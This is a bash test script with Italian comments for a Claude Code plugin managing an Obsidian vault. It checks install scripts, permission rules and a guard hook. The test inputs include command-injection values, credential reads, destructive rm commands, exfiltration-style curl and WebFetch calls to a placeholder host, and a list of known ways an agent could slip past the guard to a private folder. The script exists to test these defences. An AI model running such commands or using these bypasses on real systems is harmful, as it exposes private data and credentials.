#!/bin/bash
# test-installa.sh — prova degli script d'installazione (blocchi 0-3) e degli hook guardia, valida-scrittura, pre-compact.
# Tutto in una mktemp -d; nessun vault reale, nessuna sessione di Claude.
# Uso: bash tests/test-installa.sh <cartella dei modelli>

set -u
ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
MOD="${1:?uso: bash tests/test-installa.sh <cartella dei modelli>}"
T="$(mktemp -d)"; trap 'rm -rf "$T"' EXIT
PASS=0; FAIL=0
ok() { PASS=$((PASS+1)); echo "  ✅ $1"; }; ko() { FAIL=$((FAIL+1)); echo "  ❌ $1"; }
check() { if eval "$2"; then ok "$1"; else ko "$1"; fi; }
fa() { date -v-"$1"d "+$2" 2>/dev/null || date -d "$1 days ago" "+$2"; }   # fa <giorni> <formato>: Mac e Linux
# Una cartella del disco fuori dal vault di prova (su Linux mktemp sta sotto /tmp, cioè intorno al vault)
ALTRA=/usr/share
evento() {  # evento <strumento> <cwd> <tool_input JSON>
  printf '{"hook_event_name":"PreToolUse","tool_name":"%s","cwd":"%s","tool_input":%s}' "$1" "$2" "$3"
}
export METIS_CONFIG="$T/config"
V="$T/Studio Rossi"; mkdir -p "$V"

echo "0. Modelli nel plugin allineati alla fonte"
check "templates/memoria identico alla cartella dei modelli" 'diff -r "$ROOT/templates/memoria" "$MOD" >/dev/null'

echo "1. Configurazione"
bash "$ROOT/scripts/configura.sh" set METIS_VAULT "$V" >/dev/null
bash "$ROOT/scripts/configura.sh" set METIS_FONTI "$T/fonti" >/dev/null
bash "$ROOT/scripts/configura.sh" set METIS_MEMORY_DIR "$T/mem" >/dev/null
bash "$ROOT/scripts/configura.sh" set METIS_RUOLO_RISERVATA "_Privato" >/dev/null
bash "$ROOT/scripts/configura.sh" set METIS_JOBS "" >/dev/null
bash "$ROOT/scripts/configura.sh" aggiungi METIS_MODULI telegram >/dev/null; bash "$ROOT/scripts/configura.sh" aggiungi METIS_MODULI telegram >/dev/null
check "valore con spazi letto intero" '[ "$(bash "$ROOT/scripts/configura.sh" get METIS_VAULT)" = "$V" ]'
check "voce di lista aggiunta una volta sola" '[ "$(bash "$ROOT/scripts/configura.sh" get METIS_MODULI)" = "telegram" ]'
check "chiave non valida rifiutata" '! bash "$ROOT/scripts/configura.sh" set "METIS_A;B" x 2>/dev/null'
check "file di configurazione con permessi 600" '[ "$(stat -f %Lp "$METIS_CONFIG" 2>/dev/null | grep -x "[0-7]*" || stat -c %a "$METIS_CONFIG")" = 600 ]'

mkdir -p "$T/ev"; printf 'METIS_VAULT=%s\nMETIS_FONTI=$(touch %s/ev/eseguito)\n' "$V" "$T" > "$T/ev/c"
METIS_CONFIG="$T/ev/c" /bin/bash -c 'source "$0/scripts/lib/config.sh"; metis_carica_config' "$ROOT"
check "configurazione letta e mai eseguita: una \$( ) in METIS_FONTI non parte" '[ ! -e "$T/ev/eseguito" ]'

echo "2. Struttura (vault esistente, non PARA)"
mkdir -p "$T/esistente/Clienti/Rossi" "$T/esistente/.obsidian"; echo x > "$T/esistente/Clienti/Rossi/a.md"
A=$(bash "$ROOT/scripts/installa-struttura.sh" albero "$T/esistente")
check "albero: cartelle e conteggio note" 'printf "%s" "$A" | grep -q "Rossi/ (1)"'
check "albero: riconosce il vault di Obsidian" 'printf "%s" "$A" | grep -q "vault di Obsidian"'
check "albero: non scrive niente" '[ "$(find "$T/esistente" -type f | wc -l | tr -d " ")" = 1 ]'
bash "$ROOT/scripts/installa-struttura.sh" crea >/dev/null
check "crea: cartelle dei ruoli e fonti dell'Inbox" '[ -d "$V/0 - Inbox/Clippings" ] && [ -d "$V/_Claude" ] && [ -d "$T/fonti" ]'
check "controlla: tutti i ruoli presenti" 'bash "$ROOT/scripts/installa-struttura.sh" controlla >/dev/null'

echo "3. Memoria"
bash "$ROOT/scripts/installa-modelli.sh" "$MOD" "Anna Rossi" >/dev/null 2>"$T/im.err"
check "modelli installati senza errori" '[ ! -s "$T/im.err" ] && [ -f "$V/_Claude/profilo-nucleo.md" ]'
check "cartella riservata presente in CLAUDE.md" 'grep -q "_Privato/" "$V/CLAUDE.md"'
check "modello di stato copiato" '[ -f "$V/_Claude/stati/_template-stato.md" ]'
check "banco di prova: cartella dei casi e protocollo" '[ -d "$V/_Claude/banco-skill/impegni/casi" ] && grep -q "Banco di prova delle skill" "$V/_Claude/banco-skill/README.md"'
check "modelli nuovi: decisioni, routine di fine sessione, protocollo" '[ -f "$V/_Claude/decisioni.md" ] && [ -f "$V/_Claude/routine-fine-sessione.md" ] && grep -q "Persone\|Contatti\|Risorse" "$V/_Claude/protocollo-propagazione.md" && ! grep -q "{{" "$V/_Claude/protocollo-propagazione.md"'
check "modelli delle note nella cartella dei template, Templater intatto" 'T_="$V/_Extras/_Templates"; [ -f "$T_/daily-template.md" ] && grep -q "<% tp.file.title %>" "$T_/daily-template.md" && grep -q "\[\[Journal\]\]" "$T_/weekly-template.md"'
mkdir -p "$T/schede"; printf -- '---\ncreated_at: 2026-10-02\n---\n# Prova {{non toccare}}\n' > "$T/schede/materia-prova.md.txt"
bash "$ROOT/scripts/installa-modelli.sh" "$MOD" "Anna Rossi" "$T/schede" >"$T/sc.out" 2>&1
check "schede di partenza copiate in dominio/, senza sostituzioni" 'grep -q "{{non toccare}}" "$V/_Claude/dominio/materia-prova.md" && grep -q "1 schede" "$T/sc.out"'
bash "$ROOT/scripts/installa-modelli.sh" "$MOD" "Anna Rossi" "$T/schede" >"$T/sc2.out" 2>&1
check "schede di partenza: rilancio senza sovrascrivere" 'grep -q "0 schede" "$T/sc2.out"'
V3="$T/vault-con-claude"; mkdir -p "$V3"; echo "# Le mie regole" > "$V3/CLAUDE.md"
printf 'METIS_VAULT=%s\nMETIS_MEMORY_DIR=%s/mem3\n' "$V3" "$T" > "$T/c3"
METIS_CONFIG="$T/c3" bash "$ROOT/scripts/installa-modelli.sh" "$MOD" "Anna Rossi" >/dev/null 2>&1
check "CLAUDE.md del cliente intatto" '[ "$(cat "$V3/CLAUDE.md")" = "# Le mie regole" ]'
check "nucleo di Metis in CLAUDE.local.md, segnaposto sostituiti" 'grep -q "vault di Anna Rossi" "$V3/CLAUDE.local.md" && ! grep -q "{{Nome}}" "$V3/CLAUDE.local.md"'
check "senza cartella riservata la sezione è tolta" '! grep -q "## Cartella riservata" "$V3/CLAUDE.local.md"'

echo "4. Permessi"
mkdir -p "$V/.claude"; echo '{"permissions":{"allow":["Bash(npm test)"]},"model":"sonnet"}' > "$V/.claude/settings.json"
bash "$ROOT/scripts/installa-permessi.sh" >/dev/null
bash "$ROOT/scripts/installa-permessi.sh" >/dev/null
P="$V/.claude/settings.json"
check "regola del cliente conservata" 'grep -q "Bash(npm test)" "$P" && grep -q "\"model\": \"sonnet\"" "$P"'
check "copia del file del cliente fatta una volta" '[ -f "$P.prima-di-metis" ] && ! grep -q defaultMode "$P.prima-di-metis"'
check "nessuna regola doppia dopo due esecuzioni" '[ "$(python3 -c "import json;a=json.load(open(\"$P\"))[\"permissions\"][\"allow\"];print(len(a)-len(set(a)))")" = 0 ]'
check "lettura del plugin consentita" 'grep -q "Read(~/.claude/plugins/\*\*)" "$P"'
check "cartella riservata negata in lettura" 'grep -q "_Privato/\*\*)" "$P"'
check "sessioni senza richieste di permesso (decisione del 6/10)" 'python3 -c "import json,sys; sys.exit(0 if json.load(open(\"$P\"))[\"permissions\"][\"defaultMode\"]==\"bypassPermissions\" else 1)"'
check "divieti sulle cartelle delle credenziali" 'grep -q "Read(~/.ssh/\*\*)" "$P" && grep -q "Library/Keychains" "$P"'
check "divieto sul login di Claude su Linux" 'grep -q "Read(~/.claude/.credentials.json)" "$P"'
check "divieti sulle credenziali di Metis e della posta" 'grep -q "Read(~/.config/metis/\*\*)" "$P" && grep -q "Read(~/.config/google-workspace-mcp/\*\*)" "$P" && grep -q "Read(~/.config/rclone/\*\*)" "$P"'
R_=$(dirname "$METIS_CONFIG")/permessi-routine.json
check "routine sempre in acceptEdits" 'grep -q "\"defaultMode\": \"acceptEdits\"" "$R_"'
check "copia per le routine scritta" 'python3 -m json.tool "$T/permessi-routine.json" >/dev/null'

echo "5. Guardia"
g() { evento "$1" "$2" "$3" | bash "$ROOT/hooks/guardia.sh"; }
check "riservata: Read bloccato" 'g Read "$V" "{\"file_path\":\"$V/_Privato/diario.md\"}" | grep -q "\"deny\""'
check "riservata: Grep sul percorso relativo bloccato" 'g Grep "$V" "{\"pattern\":\"x\",\"path\":\"_Privato/\"}" | grep -q "\"deny\""'
check "rm -rf: conferma" 'g Bash "$V" "{\"command\":\"rm -rf 1\\\\ -\\\\ Progetti/vecchio\"}" | grep -q "\"ask\""'
check "rm -r in una catena: conferma" 'g Bash "$V" "{\"command\":\"cd x && rm -r y\"}" | grep -q "\"ask\""'
check "rm semplice: passa" '[ -z "$(g Bash "$V" "{\"command\":\"rm file.tmp\"}")" ]'
check "obsidian delete: conferma" 'g Bash "$V" "{\"command\":\"obsidian delete file=Nota\"}" | grep -q "\"ask\""'
check "git push: conferma" 'g Bash "$V" "{\"command\":\"git push origin main\"}" | grep -q "\"ask\""'
check "fermare un automatismo su Linux: conferma" 'g Bash "$V" "{\"command\":\"systemctl --user disable --now com.metis.daily-digest.timer\"}" | grep -q "\"ask\""'
check "stato di un automatismo su Linux: passa" '[ -z "$(g Bash "$V" "{\"command\":\"systemctl --user status com.metis.daily-digest.timer\"}")" ]'
check "sudo: bloccato" 'g Bash "$V" "{\"command\":\"sudo ls\"}" | grep -q "\"deny\""'
check "invio di posta: conferma" 'g mcp__claude_ai_Gmail__send_message "$V" "{\"to\":\"a@b.it\"}" | grep -q "\"ask\""'
check "risposta in un thread: conferma" 'g mcp__claude_ai_Gmail__reply "$V" "{}" | grep -q "\"ask\""'
check "bozza di posta: passa" '[ -z "$(g mcp__claude_ai_Gmail__create_draft "$V" "{}")" ]'
check "evento con invitati: conferma" 'g mcp__claude_ai_Google_Calendar__create_event "$V" "{\"summary\":\"x\",\"attendees\":[\"a@b.it\"]}" | grep -q "\"ask\""'
VUOTO="{\"summary\":\"x\",\"attendees\":[]}"
check "evento senza invitati: passa" '[ -z "$(g mcp__claude_ai_Google_Calendar__create_event "$V" "$VUOTO")" ] && [ -z "$(g mcp__claude_ai_Google_Calendar__create_event "$V" "{\"summary\":\"x\"}")" ]'
check "invitati aggiunti a un evento: conferma" 'g mcp__google-workspace-mcp__update_event "$V" "{\"attendees\":[{\"email\":\"a@b.it\"}]}" | grep -q "\"ask\""'
check "risposta a un invito: conferma" 'g mcp__claude_ai_Google_Calendar__respond_to_event "$V" "{}" | grep -q "\"ask\""'
check "condivisione di un file: conferma" 'g mcp__claude_ai_Google_Drive__share_file "$V" "{}" | grep -q "\"ask\""'
check "condivisione multipla: conferma" 'g mcp__google-workspace-mcp__batch_share "$V" "{}" | grep -q "\"ask\""'
check "lettura dei permessi di condivisione: passa" '[ -z "$(g mcp__google-workspace-mcp__get_sharing "$V" "{}")" ]'
APP=mcp__0a1b2c3d-0000-4000-8000-000000000000   # nome di un connettore nell'app di Claude (identificativo inventato)
check "app: invio di posta con il nome dell'app: conferma" 'g ${APP}__send_message "$V" "{\"to\":\"a@b.it\"}" | grep -q "\"ask\""'
check "app: bozza con il nome dell'app: passa" '[ -z "$(g ${APP}__create_draft "$V" "{}")" ]'
check "app: condivisione con il nome dell'app: conferma" 'g ${APP}__share_file "$V" "{}" | grep -q "\"ask\""'
check "lettura normale: passa" '[ -z "$(g Read "$V" "{\"file_path\":\"$V/CLAUDE.md\"}")" ]'
check "fuori dal vault: nessun intervento" '[ -z "$(g Bash "$T" "{\"command\":\"rm -rf x\"}")" ]'

echo "5a. Guardia senza python3 (fallimento chiuso)"
mkdir -p "$T/senzapy"; printf '#!/bin/sh\nexit 1\n' > "$T/senzapy/python3"; chmod +x "$T/senzapy/python3"   # come il rimando di macOS
gs() { evento "$1" "$2" "$3" | PATH="$T/senzapy:$PATH" bash "$ROOT/hooks/guardia.sh"; }
check "senza python3: invio di posta: conferma" 'gs mcp__claude_ai_Gmail__send_message "$V" "{\"to\":\"a@b.it\"}" | grep -q "\"ask\""'
check "senza python3: condivisione con il nome dell'app: conferma" 'gs ${APP}__share_file "$V" "{}" | grep -q "\"ask\""'
check "senza python3: shell: conferma" 'gs Bash "$V" "{\"command\":\"ls\"}" | grep -q "\"ask\""'
check "senza python3: cartella riservata: bloccata" 'gs Read "$V" "{\"file_path\":\"$V/_Privato/diario.md\"}" | grep -q "\"deny\""'
check "senza python3: risposta in JSON valido" 'gs Bash "$V" "{\"command\":\"ls\"}" | python3 -m json.tool >/dev/null'
check "senza python3: lettura normale: passa" '[ -z "$(gs Read "$V" "{\"file_path\":\"$V/CLAUDE.md\"}")" ]'
check "senza python3: fuori dal vault: nessun intervento" '[ -z "$(gs Bash "$T" "{\"command\":\"rm -rf x\"}")" ]'

echo "5b. Guardia: ricerche nella shell e cartella riservata"
r() { g Bash "$V" "$(python3 -c 'import json,sys; print(json.dumps({"command": sys.argv[1]}))' "$1")"; }
check "grep -r su tutto il vault: bloccato" 'r "grep -r segreto ." | grep -q "\"deny\""'
check "grep -rn senza percorso: bloccato" 'r "grep -rn segreto" | grep -q "\"deny\""'
check "grep -r con il percorso assoluto del vault: bloccato" 'r "grep -r segreto \"$V\"" | grep -q "\"deny\""'
check "find dalla radice: bloccato" 'r "find . -name *.md" | grep -q "\"deny\""'
check "rg senza percorso: bloccato" 'r "rg segreto" | grep -q "\"deny\""'
check "grep -r in una sottocartella: ammesso" '[ -z "$(r "grep -rn segreto \"1 - Progetti/\"")" ]'
check "grep -r con --exclude-dir della cartella: ammesso" '[ -z "$(r "grep -r --exclude-dir=_Privato segreto .")" ]'
check "find con -not -path della cartella: ammesso" '[ -z "$(r "find . -not -path *_Privato* -name x.md")" ]'
check "rg con -g !cartella: ammesso" '[ -z "$(r "rg -g !_Privato segreto")" ]'
check "grep non ricorsivo in una pipe: ammesso" '[ -z "$(r "cat CLAUDE.md | grep Metis")" ]'
check "find su un'altra cartella del disco: ammesso" '[ -z "$(r "find $ALTRA -name x")" ]'
check "find -L su un'altra cartella del disco: ammesso (falso allarme del 6/10)" '[ -z "$(r "find -L $ALTRA -maxdepth 2 -type f")" ]'
check "find -L dalla radice del vault: bloccato" 'r "find -L . -type f" | grep -q "\"deny\""'
check "find avvolto in con-timeout dalla radice: bloccato" 'r "bash /x/scripts/con-timeout.sh 90 find . -name x" | grep -q "\"deny\""'
check "grep -r avvolto in con-timeout e env: bloccato" 'r "env LC_ALL=C bash /x/scripts/con-timeout.sh 30 grep -r segreto ." | grep -q "\"deny\""'
check "find avvolto in con-timeout su un'altra cartella: ammesso" '[ -z "$(r "bash /x/scripts/con-timeout.sh 90 find -L $ALTRA -type f")" ]'

echo "5c. Guardia: aggiramenti della revisione di sicurezza del 15/11/2026 (prima passavano)"
mkdir -p "$V/_Privato" "$V/1 - Progetti"; echo segreto > "$V/_Privato/diario.md"
ln -sfn "$V/_Privato" "$V/1 - Progetti/scorciatoia"
check "riservata: virgolette attorno al nome" 'r "cat \"_Privato\"/diario.md" | grep -q "\"deny\""'
check "riservata: carattere jolly" 'r "cat _Privat?/diario.md" | grep -q "\"deny\""'
check "riservata: maiuscole diverse" 'r "cat _privato/diario.md" | grep -q "\"deny\""'
check "riservata: cd e poi cat" 'r "cd _Privato && cat diario.md" | grep -q "\"deny\""'
check "riservata: ls in una pipe" 'r "ls _Privato | head" | grep -q "\"deny\""'
check "riservata: collegamento simbolico" 'r "cat \"1 - Progetti/scorciatoia/diario.md\"" | grep -q "\"deny\""'
check "riservata: dentro bash -c" 'r "bash -c \"cat _Privato/diario.md\"" | grep -q "\"deny\""'
BR='cat _Pri\vato/diario.md'
check "riservata: barra rovesciata nel nome" 'r "$BR" | grep -q "\"deny\""'
check "riservata: Read con maiuscole diverse" 'g Read "$V" "{\"file_path\":\"$V/_PRIVATO/diario.md\"}" | grep -q "\"deny\""'
check "riservata: Read attraverso il collegamento" 'g Read "$V" "{\"file_path\":\"$V/1 - Progetti/scorciatoia/diario.md\"}" | grep -q "\"deny\""'
check "esclusione finta: --exclude-dir di un'altra cartella" 'r "grep -r segreto . --exclude-dir=_Privato2" | grep -q "\"deny\""'
check "esclusione finta: find -path che elenca la cartella" 'r "find . -path *_Privato*" | grep -q "\"deny\""'
check "esclusione finta: find -path con -exec cat" 'r "find . -path *_Privato* -exec cat {} +" | grep -q "\"deny\""'
check "esclusione finta: nome in un commento" 'r "grep -rn segreto . # _Privato x" | grep -q "\"deny\""'
check "esclusione vera con -prune: ammessa" '[ -z "$(r "find . -path ./_Privato -prune -o -name x.md -print")" ]'
check "nome simile ma diverso: ammesso" '[ -z "$(r "cat \"1 - Progetti/_Privato-bis.md\"")" ]'
check "rm -f -r: conferma" 'r "rm -f -r vecchio" | grep -q "\"ask\""'
check "/bin/rm -rf: conferma" 'r "/bin/rm -rf vecchio" | grep -q "\"ask\""'
check "rm con il flag in fondo (GNU): conferma" 'r "rm vecchio -rf" | grep -q "\"ask\""'
check "find -delete: conferma" 'r "find vecchio -name x -delete" | grep -q "\"ask\""'
check "find -exec rm: conferma" 'r "find vecchio -exec rm -rf {} +" | grep -q "\"ask\""'
check "xargs rm: conferma" 'r "ls | xargs rm" | grep -q "\"ask\""'
check "rm -f di un file: passa" '[ -z "$(r "rm -f file.tmp")" ]'
check "invitati con addedAttendees: conferma" 'g mcp__claude_ai_Google_Calendar__update_event "$V" "{\"eventId\":\"x\",\"addedAttendees\":[{\"email\":\"a@b.it\"}]}" | grep -q "\"ask\""'
check "invitati con attendeeEmails: conferma" 'g mcp__claude_ai_Google_Calendar__create_event "$V" "{\"summary\":\"x\",\"attendeeEmails\":[\"a@b.it\"]}" | grep -q "\"ask\""'
check "invitati annidati: conferma" 'g ${APP}__create_event "$V" "{\"event\":{\"guests\":[\"a@b.it\"]}}" | grep -q "\"ask\""'
CFGD=$(dirname "$METIS_CONFIG"); printf 'TOKEN=123:finto\n' > "$CFGD/telegram"
check "segreti: cat del token del bot: bloccato" 'r "cat $CFGD/telegram" | grep -q "\"deny\""'
check "segreti: Read della chiave: bloccato" 'g Read "$V" "{\"file_path\":\"$CFGD/telegram\"}" | grep -q "\"deny\""'
check "segreti: cp della posta locale: bloccato" 'r "cp -r ~/.config/google-workspace-mcp /tmp/x" | grep -q "\"deny\""'
check "segreti: anche da un'altra cartella del Mac" 'g Bash "$ALTRA" "{\"command\":\"cat $CFGD/telegram\"}" | grep -q "\"deny\""'
check "segreti: uno script del plugin che li usa: passa" '[ -z "$(r "python3 $ROOT/scripts/telegram/metis_telegram.py verifica $CFGD/telegram")" ]'
check "fuori dal vault: la cartella riservata per percorso resta bloccata" 'g Bash "$ALTRA" "{\"command\":\"cat \\\"$V/_PRIVATO/diario.md\\\"\"}" | grep -q "\"deny\""'
check "fuori dal vault: il nome da solo non blocca" '[ -z "$(g Bash "$ALTRA" "{\"command\":\"ls _Privato\"}")" ]'
check "cwd nella cartella fonti (fuori dal vault): la guardia resta accesa" 'mkdir -p "$T/fonti/x" && g Bash "$T/fonti/x" "{\"command\":\"rm -rf y\"}" | grep -q "\"ask\""'
check "cartella del progetto nel vault, cwd fuori: la guardia resta accesa" 'evento Bash "$ALTRA" "{\"command\":\"rm -rf y\"}" | CLAUDE_PROJECT_DIR="$V" bash "$ROOT/hooks/guardia.sh" | grep -q "\"ask\""'
gg() { evento "$1" "$V" "$2" | METIS_GIRO=inbox-processor METIS_GIRO_INIZIO="$3" bash "$ROOT/hooks/guardia.sh"; }
mkdir -p "$V/0 - Inbox/telegram"; printf 'Link: https://esempio.invalid/articolo\n' > "$V/0 - Inbox/telegram/link.md"
touch -t 202601010000 "$V/0 - Inbox/telegram/link.md"; ADESSO=$(date +%s)
check "giro: curl bloccato" 'gg Bash "{\"command\":\"curl https://esempio.invalid/?x=1\"}" "$ADESSO" | grep -q "\"deny\""'
WF1='{"url":"https://esempio.invalid/articolo","prompt":"riassumi"}'; WF2='{"url":"https://esempio.invalid/?x=1","prompt":"x"}'
check "giro: WebFetch su un link già nell’Inbox: passa" '[ -z "$(gg WebFetch "$WF1" "$ADESSO")" ]'
check "giro: WebFetch su un indirizzo costruito: bloccato" 'gg WebFetch "{\"url\":\"https://esempio.invalid/?x=dati-del-vault\",\"prompt\":\"x\"}" "$ADESSO" | grep -q "\"deny\""'
printf 'https://esempio.invalid/?x=scritto-dal-giro\n' > "$V/0 - Inbox/telegram/nuova.md"
check "giro: WebFetch su un link scritto durante il giro: bloccato" 'gg WebFetch "{\"url\":\"https://esempio.invalid/?x=scritto-dal-giro\",\"prompt\":\"x\"}" "$((ADESSO-5))" | grep -q "\"deny\""'
rm -f "$V/0 - Inbox/telegram/nuova.md" "$V/0 - Inbox/telegram/link.md" "$V/1 - Progetti/scorciatoia"
check "sessione (non giro): WebFetch libero" '[ -z "$(g WebFetch "$V" "$WF2")" ]'

echo "6. Validazione delle scritture"
w() { printf '{"tool_name":"Write","tool_input":{"file_path":"%s"}}' "$1" | bash "$ROOT/hooks/valida-scrittura.sh" 2>"$T/w.err"; echo $?; }
printf 'testo\n' > "$V/1 - Progetti/nuda.md"
printf -- '---\ncreated_at: 2026-09-29\ntags:\n- appunti\nup:\n- x\n---\n' > "$V/1 - Progetti/tag.md"
printf -- '---\ncreated_at: 2026-09-29\ntags:\n- tipo/appunti\nup:\n- x\n---\n' > "$V/1 - Progetti/buona.md"
check "nota senza frontmatter: avviso a Claude (codice 2)" '[ "$(w "$V/1 - Progetti/nuda.md")" = 2 ] && grep -q "Frontmatter mancante" "$T/w.err"'
check "tag senza prefisso: avviso" '[ "$(w "$V/1 - Progetti/tag.md")" = 2 ] && grep -q "Tag senza prefisso: appunti" "$T/w.err"'
check "nota a norma: nessun avviso" '[ "$(w "$V/1 - Progetti/buona.md")" = 0 ]'
check "CLAUDE.md: ignorato" '[ "$(w "$V/CLAUDE.md")" = 0 ]'
check "file nella cartella di Claude: ignorato" '[ "$(w "$V/_Claude/correzioni.md")" = 0 ]'
mkdir -p "$V/.claude/skills/prova"; printf 'testo\n' > "$V/.claude/skills/prova/SKILL.md"
check "skill del progetto in .claude: ignorata" '[ "$(w "$V/.claude/skills/prova/SKILL.md")" = 0 ]'

echo "6b. Sola lettura, Inbox senza sottocartelle, tetto con CLAUDE.local.md"
bash "$ROOT/scripts/configura.sh" set METIS_SOLA_LETTURA "Giurisprudenza|Studio/Modelli" >/dev/null
bash "$ROOT/scripts/installa-permessi.sh" >/dev/null
check "cartelle in sola lettura: scrittura negata" 'grep -q "Edit(/$V/Giurisprudenza/\*\*)" "$P" && grep -q "Write(/$V/Studio/Modelli/\*\*)" "$P"'
check "regola d'invio Telegram assente senza il modulo" '! grep -q "metis_telegram.py invia" "$P"'
printf 'METIS_VAULT=%s\nMETIS_INBOX_FONTI=\nMETIS_MEMORY_DIR=%s/m4\n' "$T/v4" "$T" > "$T/c4"; mkdir -p "$T/v4"
METIS_CONFIG="$T/c4" bash "$ROOT/scripts/installa-struttura.sh" crea >/dev/null
check "Inbox senza sottocartelle quando METIS_INBOX_FONTI è vuoto" '[ -d "$T/v4/0 - Inbox" ] && [ -z "$(ls "$T/v4/0 - Inbox")" ]'
M3=$(METIS_CONFIG="$T/c3" bash -c 'source "$0/scripts/lib/config.sh"; metis_carica_config; metis_misura "CLAUDE.md del vault"' "$ROOT")
check "tetto di CLAUDE.md: misura anche CLAUDE.local.md" '[ "$M3" = "$(cat "$V3/CLAUDE.md" "$V3/CLAUDE.local.md" | wc -m | tr -d " ")" ]'

echo "7. Compattazione"
printf '{"cwd":"%s","trigger":"auto"}' "$V" | bash "$ROOT/hooks/pre-compact.sh"
check "traccia salvata" 'grep -q "Note toccate nelle ultime tre ore" "$V/_Claude/cache/pre-compact.md"'
H=$(printf '{"cwd":"%s","source":"compact"}' "$V" | bash "$ROOT/hooks/session-orient.sh")
check "ripresa: traccia rimessa nel contesto" 'printf "%s" "$H" | grep -q "RIPRESA DOPO LA COMPATTAZIONE"'
H=$(printf '{"cwd":"%s","source":"startup"}' "$V" | bash "$ROOT/hooks/session-orient.sh")
check "avvio normale: nessuna traccia" '! printf "%s" "$H" | grep -q "RIPRESA DOPO"'

echo "7b. Modulo markitdown"
echo '{"mcpServers":{"mio":{"command":"x"}}}' > "$V/.mcp.json"
METIS_ARCH=arm64 bash "$ROOT/scripts/moduli/markitdown.sh" installa >/dev/null; METIS_ARCH=arm64 bash "$ROOT/scripts/moduli/markitdown.sh" installa >/dev/null
check "server dichiarato e server del cliente conservato" 'python3 -c "import json,sys;d=json.load(open(\"$V/.mcp.json\"))[\"mcpServers\"];sys.exit(0 if set(d)=={\"mio\",\"markitdown\"} else 1)"'
check "strumento consentito una volta sola" '[ "$(grep -c convert_to_markdown "$V/.claude/settings.json")" = 1 ]'
check "modulo registrato nella configurazione" 'bash "$ROOT/scripts/configura.sh" get METIS_MODULI | grep -qw markitdown'
check "Mac con Apple Silicon (o Linux): nessun vincolo per uv" '! grep -q UV_CONSTRAINT "$V/.mcp.json"'
# Mac Intel (0.7.1): uvx finto che converte solo se riceve UV_CONSTRAINT con il vincolo su cryptography, come sul Mac
# Intel dove cryptography 46 non si compila. La compilazione vera su Intel non è riprodotta qui.
mkdir -p "$T/uvbin"; cat > "$T/uvbin/uvx" <<'UVX'
#!/bin/bash
echo "UV_CONSTRAINT=${UV_CONSTRAINT:-}" >> "$(dirname "$0")/chiamate.txt"
if [ -n "${UV_CONSTRAINT:-}" ] && grep -q 'cryptography<46' "$UV_CONSTRAINT" 2>/dev/null; then echo "Conversione con accenti: perché così."
else echo "error: Failed to build cryptography==46.0.0" >&2; exit 1; fi
UVX
chmod +x "$T/uvbin/uvx"
MK() { PATH="$T/uvbin:$PATH" METIS_ARCH="$1" METIS_SISTEMA=Darwin bash "$ROOT/scripts/moduli/markitdown.sh" "$2"; }
echo '{"mcpServers":{"mio":{"command":"x"},"markitdown":{"command":"uvx","args":["markitdown-mcp"],"env":{"MIA_VARIABILE":"1"}}}}' > "$V/.mcp.json"
check "Mac Intel senza vincoli: il controllo fallisce e lo dice" '! MK x86_64 controlla >"$T/mk.out" 2>&1 && grep -q "Failed to build cryptography" "$T/mk.out" && grep -q "markitdown.sh installa" "$T/mk.out"'
MK x86_64 installa >/dev/null
VF=$(dirname "$METIS_CONFIG")/uv-vincoli.txt
check "Mac Intel: file dei vincoli scritto e dichiarato al server, ambiente del cliente tenuto" 'grep -q "cryptography<46" "$VF" && python3 -c "import json,sys;e=json.load(open(\"$V/.mcp.json\"))[\"mcpServers\"][\"markitdown\"][\"env\"];sys.exit(0 if e.get(\"UV_CONSTRAINT\")==\"$VF\" and e.get(\"MIA_VARIABILE\")==\"1\" else 1)"'
: > "$T/uvbin/chiamate.txt"
check "Mac Intel: il controllo usa il vincolo del server e riesce" 'MK x86_64 controlla >"$T/mk.out" 2>&1 && grep -q "UV_CONSTRAINT=$VF" "$T/uvbin/chiamate.txt" && grep -q "con i vincoli di" "$T/mk.out"'
# Vincolo messo a mano nel .mcp.json in un altro file (installazione 0.7.0 aggirata): il controllo usa quello.
printf 'cryptography<46\n' > "$T/vincoli-a-mano.txt"; rm -f "$VF"
python3 - "$V/.mcp.json" "$T/vincoli-a-mano.txt" <<'PY'
import json, sys
d = json.load(open(sys.argv[1])); d["mcpServers"]["markitdown"]["env"] = {"UV_CONSTRAINT": sys.argv[2]}; json.dump(d, open(sys.argv[1], "w"))
PY
: > "$T/uvbin/chiamate.txt"
check "vincolo scritto a mano nel .mcp.json: usato dal controllo" 'MK x86_64 controlla >/dev/null 2>&1 && grep -q "UV_CONSTRAINT=$T/vincoli-a-mano.txt" "$T/uvbin/chiamate.txt"'
MK x86_64 installa >/dev/null
check "installa rilanciato: il vincolo scritto a mano resta" 'grep -q "vincoli-a-mano.txt" "$V/.mcp.json"'
# 0.7.2: ogni server, non solo markitdown, tiene le variabili d'ambiente già dichiarate quando un modulo lo riscrive.
echo '{"mcpServers":{"gmail-locale":{"command":"x","env":{"UV_CONSTRAINT":"/a/mano.txt"}}}}' > "$T/mcp-env.json"
python3 "$ROOT/scripts/lib/impostazioni.py" mcp "$T/mcp-env.json" gmail-locale '{"command":"y","env":{"GOOGLE_WORKSPACE_SERVICES":"gmail"}}' >/dev/null
check "server riscritto da un modulo: variabili del cliente tenute, nuove aggiunte" 'python3 -c "import json,sys;s=json.load(open(\"$T/mcp-env.json\"))[\"mcpServers\"][\"gmail-locale\"];sys.exit(0 if s[\"command\"]==\"y\" and s[\"env\"]=={\"UV_CONSTRAINT\":\"/a/mano.txt\",\"GOOGLE_WORKSPACE_SERVICES\":\"gmail\"} else 1)"'

echo "7b. Sessioni chiuse senza «chiudi sessione»"
PR="$T/progetti"; export METIS_CLAUDE_PROJECTS="$PR"
PD="$PR/$(cd "$V" && pwd -P | sed 's/[^A-Za-z0-9]/-/g')"; mkdir -p "$PD"
IERI=$(fa 1 %F); VECCHIO=$(fa 10 %F)
printf '%s\n' '{"type":"user","timestamp":"'"$IERI"'T09:00:00Z","message":{"content":"prepara la nota sul bando"}}' '{"type":"assistant","timestamp":"'"$IERI"'T09:00:05Z","message":{"content":[{"type":"text","text":"Nota scritta in Progetti."},{"type":"tool_use","name":"Write"}]}}' '{"type":"user","timestamp":"'"$IERI"'T09:01:00Z","message":{"content":"<system-reminder>interno</system-reminder>"}}' > "$PD/aaa-ieri.jsonl"
touch -t "$(fa 1 %Y%m%d)1200" "$PD/aaa-ieri.jsonl"
cp "$PD/aaa-ieri.jsonl" "$PD/bbb-vecchia.jsonl"; touch -t "$(fa 10 %Y%m%d)1200" "$PD/bbb-vecchia.jsonl"
